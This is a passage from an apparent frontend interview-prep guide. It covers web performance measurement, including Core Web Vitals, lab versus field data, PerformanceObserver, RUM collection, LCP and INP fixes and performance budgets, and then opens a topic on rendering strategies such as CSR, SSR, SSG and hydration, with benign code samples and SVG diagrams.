  <rect x="182.9" y="152.6" width="4" height="37.4" fill="currentColor" fill-opacity="0.3"/>
  <rect x="188.9" y="156.8" width="4" height="33.2" fill="currentColor" fill-opacity="0.3"/>
  <rect x="194.9" y="160.6" width="4" height="29.4" fill="currentColor" fill-opacity="0.3"/>
  <rect x="200.9" y="164.0" width="4" height="26.0" fill="currentColor" fill-opacity="0.3"/>
  <rect x="206.9" y="167.0" width="4" height="23.0" fill="currentColor" fill-opacity="0.3"/>
  <rect x="212.9" y="169.6" width="4" height="20.4" fill="currentColor" fill-opacity="0.3"/>
  <rect x="218.9" y="172.0" width="4" height="18.0" fill="currentColor" fill-opacity="0.3"/>
  <rect x="224.9" y="174.1" width="4" height="15.9" fill="currentColor" fill-opacity="0.3"/>
  <rect x="230.9" y="175.9" width="4" height="14.1" fill="currentColor" fill-opacity="0.3"/>
  <rect x="236.9" y="177.6" width="4" height="12.4" fill="currentColor" fill-opacity="0.3"/>
  <rect x="242.9" y="179.0" width="4" height="11.0" fill="currentColor" fill-opacity="0.3"/>
  <rect x="248.9" y="180.3" width="4" height="9.7" fill="currentColor" fill-opacity="0.3"/>
  <rect x="254.9" y="181.4" width="4" height="8.6" fill="currentColor" fill-opacity="0.3"/>
  <rect x="260.9" y="182.4" width="4" height="7.6" fill="currentColor" fill-opacity="0.3"/>
  <rect x="266.9" y="183.2" width="4" height="6.8" fill="currentColor" fill-opacity="0.3"/>
  <rect x="272.9" y="184.0" width="4" height="6.0" fill="currentColor" fill-opacity="0.3"/>
  <rect x="278.9" y="184.7" width="4" height="5.3" fill="currentColor" fill-opacity="0.3"/>
  <rect x="284.9" y="185.3" width="4" height="4.7" fill="currentColor" fill-opacity="0.3"/>
  <rect x="290.9" y="185.8" width="4" height="4.2" fill="currentColor" fill-opacity="0.3"/>
  <rect x="296.9" y="186.3" width="4" height="3.7" fill="currentColor" fill-opacity="0.3"/>
  <rect x="302.9" y="186.7" width="4" height="3.3" fill="currentColor" fill-opacity="0.3"/>
  <rect x="308.9" y="187.1" width="4" height="2.9" fill="currentColor" fill-opacity="0.3"/>
  <rect x="314.9" y="187.4" width="4" height="2.6" fill="currentColor" fill-opacity="0.3"/>
  <rect x="320.9" y="187.7" width="4" height="2.3" fill="currentColor" fill-opacity="0.3"/>
  <rect x="326.9" y="187.9" width="4" height="2.1" fill="currentColor" fill-opacity="0.3"/>
  <rect x="332.9" y="188.2" width="4" height="1.8" fill="currentColor" fill-opacity="0.3"/>
  <rect x="338.9" y="188.4" width="4" height="1.6" fill="currentColor" fill-opacity="0.3"/>
  <rect x="344.9" y="188.5" width="4" height="1.5" fill="currentColor" fill-opacity="0.3"/>
  <rect x="350.9" y="188.7" width="4" height="1.3" fill="currentColor" fill-opacity="0.3"/>
  <rect x="356.9" y="188.8" width="4" height="1.2" fill="currentColor" fill-opacity="0.3"/>
  <rect x="362.9" y="188.9" width="4" height="1.1" fill="currentColor" fill-opacity="0.3"/>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="158.9,190.0 158.9,78.0"/>
  <text x="166.89955429060058" y="84" text-anchor="start" font-size="11.5" fill="var(--accent)">p75: the number you are judged on</text>
  <text x="392" y="128" text-anchor="end" font-size="11.5" fill="currentColor" fill-opacity=".85">slowest quarter of visits</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="76.0,214.0 76.0,197.0"/>
  <path d="M76.0,190.0L80.0,197.0L72.0,197.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="76.0" y="226" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">one lab run</text>
  <text x="200" y="250" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Illustrative. Debug in the lab, judge in the field.</text>
</svg>
```

They disagree because they measure different worlds:

- **Device & network**: lab runs on a fast simulated device; your real users include slow phones on 3G.
- **INP especially**: lab tools can only *estimate* interactivity (there's no real user clicking); field INP comes from real interactions, so it's routinely worse.
- **Caching & state**: lab is often a cold load; real users have warm caches, logged-in states, A/B variants.
- **Geography**: lab runs from one location; users are global, with varying TTFB.
- **Aggregation**: lab is one number; field is a p75 across a distribution.

The discipline: **debug in the lab, judge success in the field.** A green Lighthouse score with failing CrUX is common and means your test environment is kinder than reality.

### Q5. Walk me through diagnosing a slow-loading page. Where do you start?

Start by **measuring, not fixing.** The order:

1. **Get field data first** — Search Console / CrUX to see which CWV is actually failing at p75 (LCP? INP? CLS?) and on which devices (mobile usually). This tells you what real users hit.
2. **Reproduce in the lab** — run Lighthouse and record a DevTools Performance trace with **CPU + network throttling** matched to your users (e.g. 4x CPU, Slow 4G). Don't profile on your native fast machine.
3. **Find the biggest single cost.** For LCP: identify the LCP element (DevTools flags it) and break its time into TTFB + resource load + render delay. For INP: find the long tasks and heavy handlers. For CLS: find the shifting elements in the Experience section.
4. **Fix that one thing**, then **re-measure** — confirm the metric moved. One change at a time so you know what worked.
5. **Ship and watch the field** — lab improvement is a hypothesis; the field confirms it (and field data lags days/weeks).

The anti-pattern is skipping to step 4 with a checklist of "best practices" and adding lazy-loading, preloads, and memoization blindly. Measure first, fix the dominant cost, verify.

### Q6. How do you measure timing precisely in JavaScript? Why not `Date.now()`?

Use **`performance.now()`**, not `Date.now()`. Two reasons: it's a **high-resolution monotonic clock** (sub-millisecond, fractional) measured from page navigation start, and it's **monotonic** — it never jumps backward due to NTP adjustments or the user changing the system clock, which `Date.now()` can do mid-measurement.

```javascript
const start = performance.now();
doExpensiveWork();
const duration = performance.now() - start;   // fractional ms, reliable
console.log(`Took ${duration.toFixed(2)}ms`);
```

For structured measurement use the **User Timing API** — `performance.mark()` and `performance.measure()` — which also surface as labelled bars in the DevTools Performance panel:

```javascript
performance.mark('parse-start');
parse(data);
performance.mark('parse-end');
performance.measure('parse', 'parse-start', 'parse-end');
// shows up in DevTools + retrievable via performance.getEntriesByName('parse')
```

`Date.now()` is for wall-clock timestamps (when did this happen), not for measuring *durations*.

### Q7. What is `PerformanceObserver` and what can you observe with it?

`PerformanceObserver` lets you **subscribe to performance entries as they're recorded**, instead of polling `performance.getEntries()`. It's the modern, non-blocking way to collect metrics — including ones that only the browser can know, like when the largest element painted or when a layout shift happened.

```javascript
// Observe the Largest Contentful Paint
new PerformanceObserver((list) => {
  const entries = list.getEntries();
  const lcp = entries[entries.length - 1];   // last LCP candidate wins
  console.log('LCP:', lcp.startTime, lcp.element);
}).observe({ type: 'largest-contentful-paint', buffered: true });
```

Entry types you can observe include:

- **`largest-contentful-paint`** — LCP candidates.
- **`layout-shift`** — each shift (CLS is the largest session-window sum).
- **`event` / `first-input`** — interaction timing (basis for INP).
- **`longtask`** — main-thread tasks > 50ms.
- **`navigation`** — Navigation Timing (TTFB, DOMContentLoaded, load).
- **`resource`** — Resource Timing for every fetched asset.
- **`paint`** — FP and FCP.

`buffered: true` replays entries that occurred *before* the observer was created — important because LCP/FCP happen early. In practice you rarely wire these by hand; the **`web-vitals`** library does it correctly for you (Q8).

### Q8. How would you collect Core Web Vitals from real users (RUM)?

Use Google's **`web-vitals`** library — it measures LCP, INP, and CLS the exact way Chrome/CrUX does (including the tricky bits: LCP's "last candidate", CLS session windows, INP's worst-interaction logic) and calls you back with the final value, which you send to your analytics endpoint.

```javascript
import { onLCP, onINP, onCLS } from 'web-vitals';

function send(metric) {
  // metric = { name, value, rating, id, delta, ... }
  navigator.sendBeacon('/analytics', JSON.stringify(metric));
}

onLCP(send);
onINP(send);   // fires on visibility change / page hide — INP needs the whole visit
onCLS(send);
```

Key details:

- Use **`navigator.sendBeacon`** (or `fetch` with `keepalive`) so the report survives the page unloading.
- INP and CLS are **finalized late** (on `visibilitychange`/page hide) because they aggregate over the visit — you can't read them at load time.
- Report the **p75** across users on your dashboard to match how CWV is judged; a single average hides the slow tail.
- Segment by device type, country, and page — the aggregate hides where the real problems are.

This is your field data. It's the ground truth that lab tools only approximate, and it's what tells you whether a deploy actually helped real users.

### Q9. What commonly hurts LCP and how do you fix each cause?

LCP breaks down into **TTFB + resource load time + render delay** for the largest element (usually the hero image or headline). Attack whichever segment dominates:

- **Slow TTFB** (slow server, no CDN, no caching) → cache/CDN the HTML, faster backend, consider SSG/ISR (Rendering topic). TTFB is the floor under LCP.
- **LCP image discovered late** (referenced by CSS `background-image` or injected by JS, so the preload scanner misses it) → make it a real `<img>` and **`<link rel="preload">`** it; add `fetchpriority="high"`.
- **Large unoptimized image** → modern format (AVIF/WebP), correct dimensions, responsive `srcset`, compression.
- **Render-blocking CSS/JS** delaying paint → inline critical CSS, defer non-critical JS.
- **Client-side rendering** where the hero only appears after the JS bundle downloads, parses, and renders → SSR/SSG the above-the-fold content.
- **Web font blocking text render** → `font-display: swap`, preload the font.

```html
<!-- Preload + prioritize the LCP image so it isn't discovered late -->
<link rel="preload" as="image" href="/hero.avif" fetchpriority="high" />
```

The first move is always to **identify the LCP element** (DevTools marks it) and measure which segment — server, network, or render — is the bottleneck, then fix that one.

### Q10. What commonly hurts INP and how do you fix it?

INP is a **main-thread** problem: it measures input delay + handler processing + next paint, and it's dominated by the main thread being busy. Causes and fixes:

- **Long tasks blocking input** — a big JS chunk (hydration, third-party script, heavy computation) means the browser can't even start your handler. Fix: break up long tasks, yield to the main thread (`scheduler.yield()`), code-split, defer third-parties.
- **Heavy event handlers** — the click handler itself does too much synchronously (filter 10k items, big DOM update). Fix: do the minimum needed for the next paint, defer the rest, debounce/throttle.
- **Expensive re-renders after the interaction** — the framework re-renders a huge subtree before painting. Fix: reduce re-render scope, virtualize lists, memoize the expensive parts.
- **Layout thrashing in the handler** (Runtime topic) — reading layout after writing forces sync reflow. Fix: batch reads then writes.
- **Large DOM** making style/layout recalc slow after every interaction. Fix: shrink the DOM, virtualize.

```javascript
// Bad INP: handler does everything synchronously before paint
button.onclick = () => { const r = filterHugeList(items); render(r); };

// Better: show feedback now, do heavy work after yielding so paint happens
button.onclick = async () => {
  showSpinner();
  await (scheduler.yield?.() ?? new Promise(r => setTimeout(r)));
  render(filterHugeList(items));
};
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 256" role="img" aria-label="Doing all work in the handler delays the next paint, showing a spinner and yielding paints early" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Paint first, then do the heavy work</text>
  <text x="14" y="40" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Everything in the handler</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="20.0,52.0 20.0,65.0"/>
  <path d="M20.0,72.0L16.0,65.0L24.0,65.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="28" y="64" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">click</text>
  <rect x="20" y="72" width="250" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="145.0" y="90.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">filter and render</text>
  <rect x="274" y="72" width="54" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="301.0" y="90.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">paint</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="27.0,110.0 321.0,110.0"/>
  <path d="M328.0,110.0L321.0,114.0L321.0,106.0Z" fill="currentColor" fill-opacity=".75"/>
  <path d="M20.0,110.0L27.0,106.0L27.0,114.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="174" y="126" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">INP: long</text>
  <text x="14" y="154" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Spinner, yield, then the work</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="20.0,166.0 20.0,179.0"/>
  <path d="M20.0,186.0L16.0,179.0L24.0,179.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="28" y="178" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">click</text>
  <rect x="20" y="186" width="60" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="50.0" y="204.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">spinner</text>
  <rect x="84" y="186" width="54" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="111.0" y="204.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">paint</text>
  <rect x="142" y="186" width="190" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="237.0" y="204.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">filter and render</text>
  <rect x="336" y="186" width="52" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="362.0" y="204.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">paint</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="27.0,224.0 131.0,224.0"/>
  <path d="M138.0,224.0L131.0,228.0L131.0,220.0Z" fill="var(--accent)"/>
  <path d="M20.0,224.0L27.0,220.0L27.0,228.0Z" fill="var(--accent)"/>
  <text x="146" y="229" text-anchor="start" font-size="11.5" fill="var(--accent)">INP: short</text>
  <text x="200" y="248" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The work is the same. The user sees a response sooner.</text>
</svg>
```

INP is the metric that most directly sends you to the **Runtime & Rendering** topic — it *is* main-thread responsiveness.

### Q11. What's in the Navigation Timing and Resource Timing APIs, and when would you use them?

Both are `PerformanceObserver`/`performance.getEntries()` data sources that expose the browser's own timing breakdowns.

**Navigation Timing** (`type: 'navigation'`) — one entry for the page load, with timestamps for every phase: DNS lookup, TCP connect, TLS, request/response (→ **TTFB**), DOM parsing, `DOMContentLoaded`, and `load`. Use it to compute TTFB and see where the *document* load spends time.

```javascript
const nav = performance.getEntriesByType('navigation')[0];
const ttfb = nav.responseStart - nav.startTime;         // connection + server + network
const domReady = nav.domContentLoadedEventEnd;
```

**Resource Timing** (`type: 'resource'`) — one entry *per fetched asset* (images, scripts, CSS, XHR/fetch), with the same phase breakdown plus `transferSize`/`encodedBodySize`. Use it to find slow or oversized resources, spot render-blocking assets, detect uncompressed responses, and build a request waterfall programmatically.

```javascript
performance.getEntriesByType('resource')
  .filter(r => r.duration > 500)            // slow assets
  .forEach(r => console.log(r.name, r.duration, r.transferSize));
```

You'd use these to build **custom RUM** — e.g. reporting real-user TTFB, third-party script cost, or the load time of your API calls — beyond what the CWV library gives you. Note cross-origin resources need the `Timing-Allow-Origin` header to expose detailed timings.

### Q12. How do you use the DevTools Performance panel to find a bottleneck?

Record a trace while reproducing the problem, then read it top-down:

1. **Throttle first** — set CPU to 4x/6x slowdown and network to Slow 4G so the trace reflects real users, not your fast machine.
2. **Record** the interaction or load, then stop.
3. **Read the main thread flame chart** — wide bars are expensive. Look for **long tasks** (flagged with a red triangle / "Long task" and a striped corner). Yellow = scripting, purple = rendering/layout, green = painting.
4. **Look for forced reflows** — purple "Layout" bars mid-script, often labelled "Forced reflow is a likely performance bottleneck" (Runtime topic).
5. **Check the Experience/Layout Shift track** for CLS culprits, and the LCP marker for the largest paint.
6. **Use the Summary/Bottom-Up/Call Tree** tabs to see where total time goes by function.

Modern Chrome also has the **Performance Insights** / Core Web Vitals overlay that surfaces LCP, CLS, and INP directly with the offending element. The goal of the panel isn't a score — it's to point you at the *specific* function, asset, or reflow that's costing the most, so you fix the dominant cost instead of guessing.

### Q13. TTFB vs FCP vs LCP — what's the difference and how do they relate?

Three points on the same loading timeline, each later than the last:

```text
navigation → [ TTFB ] first byte → [ FCP ] first pixel of content → [ LCP ] largest element painted → load
             server+network         first paint                       main content
```

- **TTFB (Time to First Byte)** — how long until the *first byte* of the HTML response arrives. Pure server + network (DNS, connect, TLS, server think time). Everything downstream waits on it, so it's the floor under FCP and LCP.
- **FCP (First Contentful Paint)** — when the *first* content (any text, image, SVG) paints. Tells you the browser has started rendering something. Good ≤ 1.8s.
- **LCP (Largest Contentful Paint)** — when the *largest* content element paints — the thing the user came to see. A Core Web Vital, good ≤ 2.5s.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 238" role="img" aria-label="Two load timelines: a slow first byte pushes everything late, a slow hero delays only the largest paint" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Read the gaps between the marks</text>
  <text x="14" y="44" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Slow server: everything is late</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="14.0,78.0 386.0,78.0"/>
  <circle cx="236" cy="78" r="6" fill="currentColor" fill-opacity="0.1" stroke="currentColor" stroke-opacity=".6" stroke-width="1.4"/>
  <text x="236" y="66" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">TTFB</text>
  <circle cx="290" cy="78" r="6" fill="currentColor" fill-opacity="0.1" stroke="currentColor" stroke-opacity=".6" stroke-width="1.4"/>
  <text x="290" y="66" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">FCP</text>
  <circle cx="350" cy="78" r="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.4"/>
  <text x="350" y="66" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">LCP</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="23.0,90.0 227.0,90.0"/>
  <path d="M234.0,90.0L227.0,94.0L227.0,86.0Z" fill="var(--accent)"/>
  <path d="M16.0,90.0L23.0,86.0L23.0,94.0Z" fill="var(--accent)"/>
  <text x="125.0" y="106" text-anchor="middle" font-size="11.5" fill="var(--accent)">fix the server or CDN first</text>
  <text x="14" y="134" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Slow hero image: only LCP is late</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="14.0,168.0 386.0,168.0"/>
  <circle cx="66" cy="168" r="6" fill="currentColor" fill-opacity="0.1" stroke="currentColor" stroke-opacity=".6" stroke-width="1.4"/>
  <text x="66" y="156" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">TTFB</text>
  <circle cx="120" cy="168" r="6" fill="currentColor" fill-opacity="0.1" stroke="currentColor" stroke-opacity=".6" stroke-width="1.4"/>
  <text x="120" y="156" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">FCP</text>
  <circle cx="350" cy="168" r="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.4"/>
  <text x="350" y="156" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">LCP</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="135.0,180.0 335.0,180.0"/>
  <path d="M342.0,180.0L335.0,184.0L335.0,176.0Z" fill="var(--accent)"/>
  <path d="M128.0,180.0L135.0,176.0L135.0,184.0Z" fill="var(--accent)"/>
  <text x="235.0" y="196" text-anchor="middle" font-size="11.5" fill="var(--accent)">preload or shrink the big element</text>
  <text x="200" y="230" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Same LCP in both, different cause. Not to scale.</text>
</svg>
```

They relate causally: a bad TTFB makes FCP and LCP bad no matter what you do on the client, so fix the server/CDN first. A good TTFB and FCP but bad LCP means the *big* element (hero image, main heading) is slow — preload/optimize it. FCP much earlier than LCP can mean a fast skeleton but slow real content. Reading the gaps between them tells you *which layer* to fix.

### Q14. Someone says "just add `useMemo` / lazy-load everything to make it faster." What's wrong with that?

It's **optimizing without measuring** — the cardinal sin. The advice assumes it knows the bottleneck; usually it doesn't, and it adds cost:

- **`useMemo`/memoization isn't free** — it costs a comparison every render plus retained memory. If the memoized work was cheap, you've made the code slower *and* harder to read. Memoize where a profiler shows real, repeated cost — not reflexively.
- **Lazy-loading everything** can *hurt* — lazy-loading above-the-fold images delays LCP; over-splitting the bundle creates request waterfalls and more round trips; lazy-loading the wrong route makes the common path slower.
- **It ignores the actual dominant cost.** If your problem is a 900ms TTFB or a render-blocking third-party script, no amount of `useMemo` helps.

The correct answer: **measure first.** Get field data to see which metric fails, profile with throttling to find the biggest single cost, fix *that*, and re-measure to confirm it moved. "Add X everywhere" is a checklist, not a diagnosis. Senior performance work is targeted: one measured bottleneck, one fix, one verification — repeat.

### Q15. What is a performance budget and how do you enforce it?

A **performance budget** is a hard limit on metrics or resource sizes that you agree not to exceed — e.g. "LCP ≤ 2.5s at p75", "JS bundle ≤ 200KB gzipped", "no more than 50 requests", "CLS ≤ 0.1". It turns performance from a vague aspiration into a **checkable constraint** so regressions get caught before they ship.

Two kinds:

- **Metric budgets** — CWV thresholds (LCP/INP/CLS) and timings (TTFB, FCP).
- **Resource budgets** — total JS/CSS/image bytes, request count, third-party weight.

Enforcement:

- **In CI**, run **Lighthouse CI** with assertions that fail the build if a budget is breached; or use bundle-size tools (`bundlesize`, `size-limit`) to block a PR that bloats the JS.
- **Bundler budgets** — webpack/Vite can warn or error when a chunk exceeds a size.
- **Field monitoring** — dashboards/alerts on RUM p75 so real-user regressions page you even if CI passed.

```text
# Example Lighthouse CI assertion (conceptual)
assert:
  largest-contentful-paint: ["error", { maxNumericValue: 2500 }]
  total-byte-weight:        ["error", { maxNumericValue: 500000 }]
```

The value is **preventing slow creep** — performance degrades one "small" dependency and one un-preloaded image at a time. A budget makes each regression visible and forces a conscious tradeoff (lab CI budget) while field alerts catch what the lab missed.

## Rendering Strategies

### Summary

**What this topic covers**

The single biggest architectural decision in a modern web app is **where and when the HTML gets produced** — on the client at runtime, on the server per request, at build time, or some blend. This topic covers the strategies and their tradeoffs, framework-agnostically: **CSR** (client-side rendering — ship JS, render in the browser), **SSR** (server-side rendering — HTML per request, then **hydration**), **SSG** (static site generation — HTML at build time), **ISR** (incremental static regeneration — static with scheduled revalidation), and the newer **streaming SSR** and **islands / partial hydration**. The 15 questions here train you to reason about the tradeoff curve — first paint vs interactivity vs SEO vs server cost — and to **choose per page**, not per app. The central concept threaded through all of it is **hydration**: the cost of making server-rendered HTML interactive, and the "uncanny valley" where a page *looks* ready but doesn't respond. This topic makes the CSR-vs-SSR debate concrete and measurable, connecting directly to the LCP/INP/TTFB metrics from the Measurement topic. Frameworks (Next, Remix, Astro, SvelteKit) appear only as examples of the general patterns.

**Mental model**

Every strategy answers one question — **"who builds the HTML the user first sees, and when?"** — and every answer trades the same four things: **first paint** (how fast content appears), **interactivity** (how fast it responds), **SEO/robustness** (does content exist without JS), and **server cost/complexity**. CSR pushes *everything* to the client: the server sends a near-empty shell and a JS bundle, the browser builds the DOM. Fast repeat navigation and cheap servers, but a slow, blank first paint and SEO/JS-dependency risk. SSR moves the *first* render to the server: real HTML arrives fast (good FCP/LCP, good SEO), but then the browser must **hydrate** — re-run the JS to attach event listeners — and during that gap the page looks ready but isn't (the uncanny valley, bad INP). SSG does the server render *at build time* and serves static files (fastest + cheapest + robust) but the content is frozen until the next build. ISR is SSG that quietly re-renders on a schedule to stay fresh. The frontier — **streaming** and **islands** — attacks hydration cost by sending HTML in chunks and hydrating only the interactive bits. The senior move is that this is a **per-page** decision.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 319" role="img" aria-label="Timelines for CSR, SSR and SSG showing blank, visible but not interactive, and interactive periods" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="15" text-anchor="middle">Seen is not the same as usable</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="10" y="54" text-anchor="start">CSR</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="46" y="54" text-anchor="start">built in the browser</text>
  <rect fill="none" stroke="currentColor" stroke-opacity=".45" stroke-width="1.2" stroke-dasharray="4 3" x="10" y="62" width="230" height="28" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="125" y="80" text-anchor="middle">blank until JS runs</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="240" y="62" width="150" height="28" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="315" y="80" text-anchor="middle">usable</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="10" y="120" text-anchor="start">SSR</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="46" y="120" text-anchor="start">built on the server, per request</text>
  <rect fill="none" stroke="currentColor" stroke-opacity=".45" stroke-width="1.2" stroke-dasharray="4 3" x="10" y="128" width="100" height="28" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="60" y="146" text-anchor="middle">blank</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="110" y="128" width="130" height="28" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="175" y="146" text-anchor="middle">seen, dead clicks</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="240" y="128" width="150" height="28" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="315" y="146" text-anchor="middle">usable</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="10" y="186" text-anchor="start">SSG</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="46" y="186" text-anchor="start">built once, at build time</text>
  <rect fill="none" stroke="currentColor" stroke-opacity=".45" stroke-width="1.2" stroke-dasharray="4 3" x="10" y="194" width="50" height="28" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="35" y="212" text-anchor="middle">blank</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="60" y="194" width="130" height="28" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="125" y="212" text-anchor="middle">seen, dead clicks</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="190" y="194" width="200" height="28" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="290" y="212" text-anchor="middle">usable</text>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="10,238 382,238"/>
  <path fill="currentColor" fill-opacity=".8" d="M390,238L382,242.5L382,233.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="255" text-anchor="middle">time (schematic, not to scale)</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="278" text-anchor="middle">The middle band is hydration: the page looks ready</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="293" text-anchor="middle">while JS attaches its handlers. Islands shrink it</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="308" text-anchor="middle">by hydrating only the interactive parts.</text>
</svg>
```

**Key terms**

- **CSR (Client-Side Rendering)** — server sends a shell + JS; the browser renders the DOM. Fast subsequent nav, slow first paint, SEO/JS cost.
- **SSR (Server-Side Rendering)** — HTML generated on the server *per request*, then hydrated on the client.
- **Hydration** — the client re-runs the component code over the server HTML to attach event listeners and state, making it interactive.
- **SSG (Static Site Generation)** — HTML generated at **build time**; served as static files from a CDN.
- **ISR (Incremental Static Regeneration)** — SSG that revalidates/regenerates pages on a schedule or on-demand after the build.
- **Streaming SSR** — the server flushes HTML in chunks as it's ready (`Transfer-Encoding: chunked`), so the browser paints earlier.
- **Islands / partial hydration** — most of the page is static HTML; only interactive "islands" ship and hydrate JS.
- **Time to Interactive (TTI) gap** — the window where content is visible (post-FCP/LCP) but not yet interactive (pre-hydration).
- **Uncanny valley (of interactivity)** — the page looks fully loaded but clicks/inputs do nothing because hydration hasn't finished.
- **Preload scanner** — the browser's early HTML scan that fetches assets before the main parser reaches them; streaming keeps it fed.
- **RSC (React Server Components)** — components that render on the server and *never* ship their JS to the client; one framework's take on reducing hydration.

**Why interviewers ask this**

Because rendering strategy is where architecture meets performance, and it's a common source of confidently-wrong answers. The junior signal is treating it as a binary religious war ("SSR is always better for SEO") or not knowing what hydration *is*. The senior signal is (1) knowing the tradeoff curve — that SSR helps LCP/SEO but can *hurt* INP because of hydration; (2) choosing **per page** — a marketing page is SSG, a dashboard behind auth is CSR, a product page is SSR/ISR; and (3) understanding the modern frontier — why streaming and islands exist (to cut the hydration tax) and what problem RSC/partial hydration solve. Interviewers also use this to probe whether you connect architecture to *metrics*: "SSR improves LCP but watch INP during hydration" is exactly the lab-vs-field, loading-vs-interactivity reasoning from the Measurement topic. It separates people who pick a framework by default from people who reason about the tradeoff.

**Common confusions**

- "SSR means no JavaScript on the client" — no. SSR sends HTML *and* the JS bundle; the client still downloads and runs it to **hydrate**. You often ship *more* total work than CSR, just in a better order.
- "SSG and SSR are the same because both send HTML" — timing differs completely: SSG renders once at **build**, SSR renders **per request**. SSG can't show per-user or real-time data without client fetching.
- "Hydration is free / instant" — it's often the single biggest cause of poor INP; hydrating a large tree blocks the main thread right when the user starts interacting.
- "CSR is always bad for SEO" — modern crawlers execute JS, but it's slower/less reliable and risky for content you *must* have indexed; SSR/SSG is the safe choice there.
- "Streaming SSR makes hydration faster" — streaming improves *first paint* (TTFB→FCP), not hydration cost by itself; islands/partial hydration and RSC are what cut hydration.
